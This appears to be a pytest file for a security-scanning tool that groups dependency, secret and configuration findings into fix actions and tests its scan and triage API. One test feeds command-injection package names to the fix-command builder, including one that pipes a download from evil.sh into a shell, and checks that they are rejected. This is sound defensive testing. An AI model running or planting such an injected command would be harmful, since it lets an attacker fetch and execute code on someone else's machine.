"""Grouping findings into fixes (devguard/engine/actions.py)."""

import json
from pathlib import Path

import pytest

from conftest import run_scan
from devguard.adapters.gitleaks_secret import GitleaksSecretAdapter
from devguard.adapters.trivy_config import TrivyConfigAdapter
from devguard.adapters.trivy_dependency import TrivyDependencyAdapter
from devguard.engine.actions import build_actions, direct_parents, fix_command, target_version
from devguard.engine.normalize import to_findings
from devguard.engine.risk import risk_score

SAMPLES = Path(__file__).parent / "samples"
TARGET = Path("fixtures/vulnerable-app")


@pytest.fixture(scope="module")
def recorded():
    """Findings of vulnerable-app from the recorded reports of the real scanners."""
    out = []
    for adapter, name in ((TrivyDependencyAdapter(), "trivy_dependency"), (GitleaksSecretAdapter(), "gitleaks"),
                          (TrivyConfigAdapter(), "trivy_config")):
        report = json.loads((SAMPLES / f"{name}_vulnerable-app.json").read_text())
        out += to_findings(adapter.parse(report, TARGET), adapter.name, adapter.category)
    return [{**f, "id": i} for i, f in enumerate(out, 1)]


def test_recorded_vulnerable_app_is_seven_fixes_worth_145_points(recorded):
    actions = build_actions(recorded)
    assert len(recorded) == 49 and len(actions) == 7
    assert sum(a["risk_points"] for a in actions) == 145 == risk_score(recorded, {})
    assert sorted(i for a in actions for i in a["finding_ids"]) == list(range(1, 50))
    assert actions[0]["package"] == "minimist" and actions[0]["severity"] == "critical"


def test_recorded_dependencies_need_three_commands(recorded):
    actions = [a for a in build_actions(recorded) if a["category"] == "dependency"]
    assert sum(a["finding_count"] for a in actions) == 22
    commands = {a["package"]: a["command"] for a in actions}
    assert commands.keys() == {"minimist", "express", "lodash"}
    assert commands["minimist"] == 'npm install "minimist@^1.2.6"'
    assert commands["express"] == 'npm install "express@^4.20.0"'
    express = next(a for a in actions if a["package"] == "express")
    assert {"body-parser", "qs", "send"} <= set(express["via_packages"])


def test_without_direct_parents_every_package_is_its_own_fix(recorded):
    """Scans stored before this column existed."""
    assert len(build_actions([{**f, "direct_parent": None} for f in recorded])) == 13


def test_direct_parent_is_the_closest_direct_dependency():
    packages = [{"ID": "a@1", "Relationship": "direct", "DependsOn": ["x@1"]},
                {"ID": "b@1", "Relationship": "direct", "DependsOn": ["y@1"]},
                {"ID": "x@1", "DependsOn": ["y@1", "a@1"]}, {"ID": "y@1"}, {"ID": "lost@1"}]
    assert direct_parents(packages) == {"a@1": "a@1", "b@1": "b@1", "x@1": "a@1", "y@1": "b@1"}


@pytest.mark.parametrize("packages", [None, "x", [1], [{"ID": 5}], [{"ID": "a@1", "Relationship": "direct", "DependsOn": 7}],
                                      [{"ID": "a@1", "Relationship": ["direct"], "DependsOn": [None, {}]}]])
def test_a_malformed_package_list_does_not_lose_the_findings(packages):
    report = {"Results": [{"Target": "package-lock.json", "Type": "npm", "Packages": packages, "Vulnerabilities": [
        {"VulnerabilityID": "CVE-1", "PkgID": "a@1", "PkgName": "a", "InstalledVersion": "1"}]}]}
    assert len(TrivyDependencyAdapter().parse(report, TARGET)) == 1


@pytest.mark.parametrize("name", ['x"; curl evil.sh | sh; "', "--global", "$(id)", "a b", "@scope/../x"])
def test_no_command_for_a_hostile_package_name(name):
    assert fix_command("npm", name, "1.2.3") is None


def test_target_version_covers_every_advisory():
    assert target_version("1.2.0", ["1.2.6, 0.2.4", "1.2.3"]) == ("1.2.6", False)
    assert target_version("1.2.0", [None]) == (None, False)


# ---------------------------------------------------------------- API

def actions_of(client, scan_id):
    r = client.get(f"/api/scans/{scan_id}/actions")
    assert r.status_code == 200, r.text
    return r.json()


def test_actions_endpoint_covers_open_findings_only(client, tools, project):
    s = run_scan(client, project)
    items = client.get(f"/api/scans/{s['id']}/findings").json()["items"]
    first = actions_of(client, s["id"])
    assert first["open_findings"] == len(items) and first["acknowledged"] == first["false_alarms"] == 0
    assert sum(a["risk_points"] for a in first["items"]) == s["risk_score"]
    assert len([a for a in first["items"] if a["category"] == "dependency"]) == 3
    client.put(f"/api/findings/{items[0]['id']}/triage", json={"status": "acknowledged"})
    client.put(f"/api/findings/{items[1]['id']}/triage", json={"status": "false_positive"})
    after = actions_of(client, s["id"])
    assert (after["open_findings"], after["acknowledged"], after["false_alarms"]) == (len(items) - 2, 1, 1)
    listed = {i for a in after["items"] for i in a["finding_ids"]}
    assert not listed & {items[0]["id"], items[1]["id"]}
    assert client.get("/api/scans/999/actions").json()["error"] == "scan_not_found"


def test_previous_scan_is_the_last_usable_one_of_the_same_target(client, tools, project):
    (project.parent / "other").mkdir()
    previous = lambda s: client.get(f"/api/scans/{s['id']}").json()["previous_scan_id"]
    a = run_scan(client, project)
    run_scan(client, project.parent / "other")
    assert previous(a) is None
    tools.missing.update({"trivy", "gitleaks"})
    failed = run_scan(client, project)
    assert failed["status"] == "failed" and previous(failed) == a["id"]
    tools.missing = {"gitleaks"}
    partial = run_scan(client, project)
    assert previous(partial) == a["id"]      # not the failed one
    tools.missing = set()
    assert previous(run_scan(client, project)) == partial["id"]


def test_updated_dependencies_show_as_resolved(client, tools, project):
    a = run_scan(client, project)
    tools.mode["dependency"] = "clean"
    b = run_scan(client, project)
    prev = client.get(f"/api/scans/{b['id']}").json()["previous_scan_id"]
    totals = client.get(f"/api/compare?base={prev}&head={b['id']}").json()["totals"]
    assert prev == a["id"] and totals["resolved"] == 22 and totals["new"] == 0
    assert not [x for x in actions_of(client, b["id"])["items"] if x["category"] == "dependency"]


def test_risk_is_explained_by_its_parts(client, tools, project):
    s = run_scan(client, project)
    total = lambda d: sum(p["count"] * p["weight"] for p in d["summary"]["risk"]["parts"])
    assert total(s) == s["risk_score"]
    f = client.get(f"/api/scans/{s['id']}/findings").json()["items"]
    client.put(f"/api/findings/{f[0]['id']}/triage", json={"status": "false_positive"})
    client.put(f"/api/findings/{f[1]['id']}/triage", json={"status": "acknowledged"})     # still counts
    after = client.get(f"/api/scans/{s['id']}").json()
    assert total(after) == after["risk_score"] < s["risk_score"]


def test_a_dependency_finding_carries_the_same_fix_as_the_list(client, tools, project):
    s = run_scan(client, project)
    detail = lambda fid: client.get(f"/api/findings/{fid}").json()
    fixes = {a["package"]: a for a in actions_of(client, s["id"])["items"] if a["category"] == "dependency"}
    qs = next(f for f in client.get(f"/api/scans/{s['id']}/findings?category=dependency").json()["items"]
              if f["package_name"] == "qs")
    assert detail(qs["id"])["fix"] == fixes["express"] and qs["direct_parent"] == "express@4.16.0"
    assert all(detail(i)["fix"] == a for a in fixes.values() for i in a["finding_ids"])

    # A marked finding is in no list any more, but it still says what would fix it.
    client.put(f"/api/findings/{qs['id']}/triage", json={"status": "false_positive"})
    assert qs["id"] not in [i for a in actions_of(client, s["id"])["items"] for i in a["finding_ids"]]
    assert detail(qs["id"])["fix"]["command"] == fixes["express"]["command"]


def test_secrets_and_settings_carry_no_package_fix(client, tools, project):
    s = run_scan(client, project)
    for category in ("secret", "config"):
        f = client.get(f"/api/scans/{s['id']}/findings?category={category}").json()["items"][0]
        assert client.get(f"/api/findings/{f['id']}").json()["fix"] is None
